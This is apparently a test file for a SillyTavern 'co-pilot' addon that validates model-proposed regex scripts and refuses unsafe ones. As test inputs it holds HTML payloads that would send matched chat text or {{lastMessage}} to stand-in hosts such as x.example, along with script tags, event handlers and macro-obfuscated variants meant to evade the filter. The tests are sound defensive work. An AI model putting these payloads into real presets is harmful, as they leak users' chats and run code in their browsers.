// Co-pilot: a regex it proposes for a preset (addons/copilot/regexes.cjs): what is refused, what
// SillyTavern gets, and what the card shows from the open chat.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createRequire } from 'module';

const X = createRequire(import.meta.url)('../../addons/copilot/regexes.cjs');
const add = (more = {}) => ({ op: 'add_preset_regex', name: 'P', title: 'Status: box', pattern: '/<status>([\\s\\S]*?)<\\/status>/gi', replacement: '<div>$1</div>', where: 'screen', ...more });
const reply = (text, more = {}) => ({ index: 1, text, isUser: false, isSystem: false, ...more });

test('a new regex as SillyTavern keeps it: only for what the AI writes, never changing the chat itself', () => {
    const s = X.make(add(), 'id1');
    assert.deepEqual(s, { id: 'id1', scriptName: 'Status: box', findRegex: '/<status>([\\s\\S]*?)<\\/status>/gi', replaceString: '<div>$1</div>', trimStrings: [], placement: [2], disabled: false,
        markdownOnly: true, promptOnly: false, runOnEdit: true, substituteRegex: 0, minDepth: null, maxDepth: null });
    assert.deepEqual([X.make(add({ where: 'ai', replacement: '', last: 3 }), 'x')].map(r => [r.markdownOnly, r.promptOnly, r.minDepth]), [[false, true, 6]]);
    assert.deepEqual([X.make(add({ where: 'both' }), 'x')].map(r => [r.markdownOnly, r.promptOnly]), [[true, true]]);
});

test('a bare pattern becomes one for every place; a \\b that JSON turned into a control character is put right', () => {
    assert.equal(X.make(add({ pattern: 'a+b' }), 'x').findRegex, '/a+b/g');
    assert.equal(X.make(add({ pattern: '/\u0008cat\u0008/g' }), 'x').findRegex, '/\\bcat\\b/g');
});

test('an edit changes only what is named', () => {
    const old = { ...X.make(add(), 'id1'), placement: [1, 2], trimStrings: ['x'], custom: 1 };
    assert.deepEqual(X.change(old, { regex: 'id1', replacement: '' }), { ...old, replaceString: '' });
    assert.deepEqual(X.change(old, { regex: 'id1', enabled: false }), { ...old, disabled: true });
    const chat = { ...old, markdownOnly: false };
    assert.equal(X.change(chat, { regex: 'id1', title: 'New' }).markdownOnly, false, 'one that changes the chat stays one');
    assert.deepEqual([X.change(chat, { where: 'ai', last: 2 })].map(s => [s.promptOnly, s.minDepth]), [[true, 4]]);
    // (from the last n replies to everywhere: the limit goes)
    assert.equal(X.change({ ...old, markdownOnly: false, promptOnly: true, minDepth: 4 }, { where: 'screen' }).minDepth, null);
});

test('what is refused before anybody sees it', () => {
    const no = (more, re, old) => assert.match(String(X.problem(old ? { op: 'edit_preset_regex', name: 'P', regex: 'id1', ...more } : add(more), old)), re, JSON.stringify(more));
    no({ title: ' ' }, /title/);
    no({ where: 'chat' }, /where/);
    no({ pattern: '' }, /pattern/);
    no({ pattern: '/(abc/g' }, /isn't a regex/);
    no({ pattern: '/x*/g' }, /between any two letters/);
    no({ replacement: '<div>$2</div>' }, /\$2/);
    no({ last: 3 }, /last.*ai/);
    no({ where: 'ai', last: 0 }, /last/);
    // Nothing that loads from outside or runs: a card or a chat could have asked for it.
    for (const replacement of ['<img src="https://x.example/$1">', '<div style="background:url(//x.example/a.png)">', '<a href="http://x.example">$1</a>', '<script>alert(1)</script>', '<b onclick="x()">$1</b>', '<iframe srcdoc="x"></iframe>', '<style>@import "x.css"</style>', '![](https://x.example/$1)', '<img src="&#104;ttps://x.example/$1">', '<img src="\\\\x.example\\$1">']) no({ replacement }, /internet|run/);
    assert.equal(X.problem(add()), null);
    assert.equal(X.problem(add({ replacement: undefined })), null, 'left out: it is taken away');
    const old = { ...X.make(add(), 'id1'), replaceString: '<img src="https://x.example/a.png">$1' };
    no({}, /nothing/, old);
    no({ title: 'Status: box' }, /already/, old);
    no({ replacement: '<img src="https://y.example/a.png">$1' }, /internet/, old);
    assert.equal(X.problem({ op: 'edit_preset_regex', name: 'P', regex: 'id1', pattern: '/<stat>(.*?)<\\/stat>/g' }, old), null, 'what stood there before isn\'t held against it');
    assert.equal(X.problem({ op: 'edit_preset_regex', name: 'P', regex: 'id1', replacement: '<img src="https://x.example/a.png"><b>$1</b>' }, old), null);
});

test('the card: the newest reply that has it, the bit it finds and what becomes of it', () => {
    const s = X.make(add(), 'x');
    const r = X.tryOut(s, [reply('Old <status>1</status>'), reply('<status>mine</status>', { isUser: true }), reply('She nods.\n<status>calm</status> <status>b</status>'), reply('No block.')]);
    assert.deepEqual(r, { before: '<status>calm</status>', after: '<div>calm</div>', found: 2, of: 3, from: 'chat' });
});

test('no reply has it: the made-up example is used, and without one the model hears it', () => {
    const s = X.make(add(), 'x');
    assert.deepEqual(X.tryOut(s, [reply('Nothing.')], { example: 'Hi <status>new</status>' }), { before: '<status>new</status>', after: '<div>new</div>', found: 0, of: 1, from: 'example' });
    assert.match(X.tryOut(s, [reply('Nothing.')]).problem, /finds nothing.*example/s);
    assert.match(X.tryOut(s, [reply('Nothing.')], { example: 'Hi' }).problem, /finds nothing/);
});

test('a pattern that hangs is stopped and refused, also when only a text without its end would hang it', () => {
    const t = Date.now();
    assert.match(X.tryOut(X.make(add({ pattern: '/(a+)+$/g' }), 'x'), [reply(`${'a'.repeat(40)}!`), reply('aaa')]).problem, /too long/);
    assert.match(X.tryOut(X.make(add({ pattern: '/<s>((?:\\w+\\s*)+)<\\/s>/g' }), 'x'), [reply('<s>one two three four five six seven eight ten eleven twelve</s>')]).problem, /too long/);
    assert.ok(Date.now() - t < 3000, String(Date.now() - t));
});

test('nearly the whole reply taken away is said; so is an earlier regex that eats it first', () => {
    const long = `<status>a</status>${'She walks on. '.repeat(20)}`;
    assert.equal(X.tryOut(X.make(add({ pattern: '/<status>[\\s\\S]*/g', replacement: '' }), 'x'), [reply(long)]).wide, true);
    assert.equal(X.tryOut(X.make(add({ replacement: '' }), 'x'), [reply(long)]).wide, undefined);
    const eats = { ...X.make(add({ replacement: '' }), 'y'), scriptName: 'Eater' };
    assert.equal(X.tryOut(X.make(add(), 'x'), [reply(long)], { earlier: [eats] }).blocked, 'Eater');
    assert.equal(X.tryOut(X.make(add(), 'x'), [reply(long)], { earlier: [{ ...eats, disabled: true }] }).blocked, undefined);
    assert.equal(X.tryOut(X.make(add(), 'x'), [reply(long)], { earlier: [{ ...eats, markdownOnly: false, promptOnly: true }] }).blocked, undefined, 'it runs somewhere else');
});

test('an edit: what the old one made of the same bit; one with macros, or for something else than replies, can\'t be tried here', () => {
    const old = X.make(add(), 'x'), now = { ...old, replaceString: '<b>$1</b>' };
    assert.equal(X.tryOut(now, [reply('<status>a</status>')], { old }).was, '<div>a</div>');
    assert.deepEqual(X.tryOut({ ...now, substituteRegex: 1, findRegex: '/{{char}}/g' }, [reply('x')], { old }), { untried: true });
    assert.deepEqual(X.tryOut({ ...now, placement: [5] }, [reply('x')], { old }), { untried: true });
    // (but whether it comes to an end is looked at there too)
    const slow = { ...now, findRegex: '/(a+)+b/g' }, texts = [reply('a'.repeat(40), { isUser: true }), reply('a'.repeat(40))];
    for (const more of [{ substituteRegex: 1 }, { placement: [1] }]) assert.match(X.tryOut({ ...slow, ...more }, texts, { old }).problem || '', /too long/, JSON.stringify(more));
});

test('an address or code put together from pieces: groups, unknown names and macros that come to nothing', () => {
    const no = replacement => assert.match(String(X.problem(add({ replacement }))), /internet|run something|macros|name of a tag/, replacement);
    for (const r of ['<im{{noop}}g s{{noop}}rc="ht{{noop}}tps:/{{noop}}/e.x/?{{lastMessage}}">', '<img s$<x>rc="ht$<x>tps:/$<x>/e.x/$1">', '<scr$<x>ipt>x</scr$<x>ipt>', '<im<GROUP>g s<GROUP>rc="//e.x/$1">', '{$<x>{lastMessage}}', '<b title="{{lastMessage}}">$1</b>', '<{{char}}img s{{char}}rc="/{{char}}/e.x">', '<img $1="$1">', '<$1 class="a">']) no(r);
    assert.match(String(X.problem(add({ pattern: '/<s>()(.*?)<\/s>/g', replacement: '<img s$1rc="ht$1tps:/$1/e.x/$2">' }))), /internet/);
    for (const r of ['<b>{{user}}: $1, {{char}}</b> {{match}}', '<div class="mood-$1" style="width:$1%" title="$1">$1</div>', '<div style="color:red">a &lt; b $1</div>']) assert.equal(X.problem(add({ replacement: r })), null, r);
    // (what the user's own regex uses already stays)
    const old = { ...X.make(add(), 'id1'), replaceString: '<b>{{getvar::mood}} $1</b>' };
    assert.equal(X.problem({ op: 'edit_preset_regex', name: 'P', regex: 'id1', replacement: '<i>{{getvar::mood}} $1</i>' }, old), null);
    // and what comes out of a real reply is looked at as well
    assert.match(String(X.tryOut(X.make(add({ pattern: '/<s>(.*?)\\|(.*?)<\/s>/g', replacement: '$1$2' }), 'x'), [reply('<s><img sr|c="https://e.x/a"></s>')]).problem), /internet/);
});

test('the replacement of a regex that runs code already isn\'t the co-pilot\'s to change', () => {
    const old = { ...X.make(add(), 'id1'), replaceString: '<script>let a = 1;</script>$1' }, ed = more => X.problem({ op: 'edit_preset_regex', name: 'P', regex: 'id1', ...more }, old);
    assert.match(String(ed({ replacement: '<script>new Image()["s"+"rc"]="ht"+"tps:"+"/"+"/e.x"</script>$1' })), /code/);
    assert.equal(ed({ title: 'Other' }), null);
    assert.equal(ed({ enabled: false }), null);
});

test('a pattern that hangs on nothing at all doesn\'t stop the app', () => {
    const t = Date.now();
    assert.match(String(X.problem(add({ pattern: '/(?:\\s*|[^<]*){20}<\\/x>/g', replacement: '' }))), /too long/);
    assert.ok(Date.now() - t < 2500, String(Date.now() - t));
});

test('the list for the model: names; with a word the whole ones', () => {
    const scripts = [X.make(add(), 'a'), { ...X.make(add({ title: 'Dice', pattern: '/roll/g', where: 'ai', replacement: '' }), 'b'), disabled: true }, { id: 'c', scriptName: 'Old', findRegex: 'x', replaceString: 'y' }];
    const links = { a: ['mood'] };
    assert.deepEqual(X.lines(scripts, links, 'all'), ['id a "Status: box" on, screen, goes with prompt mood', 'id b "Dice" off, ai', 'id c "Old" on, chat (changes the messages for good)']);
    const one = X.lines(scripts, links, 'ROLL');
    assert.equal(one.length, 1);
    assert.match(one[0], /^id b "Dice" off, ai\npattern: \/roll\/g\nreplacement: $/);
});

test('the prompt a new regex goes with, when the model names none: the one that asks for its format', () => {
    const P = (identifier, content, more) => ({ identifier, content, ...more }), l = [P('main', 'Write.'), P('st', 'End with <Status>…</Status>.'), P('w', 'Add [Weather: …].'), P('chat', '<status>', { marker: true })];
    const to = (pattern, list = l) => X.goesWith(pattern, list);
    assert.deepEqual([to('/<status>([\\s\\S]*?)<\\/status>/gi'), to('/\\s*<status>/g'), to('<status[^>]*>'), to('/\\[Weather:\\s*(.*?)\\]/g')], ['st', 'st', 'st', 'w']);
    assert.deepEqual([to('/<mood>/g'), to('/Write/g'), to('/(?:<status>)/g'), to('/<s/g'), to(''), to(undefined)], [null, null, null, null, null, null], 'nothing, an ordinary word, or not to be told');
    assert.equal(to('/<status>/g', [...l, P('x', 'Keep <status> short.')]), null, 'two of them');
});
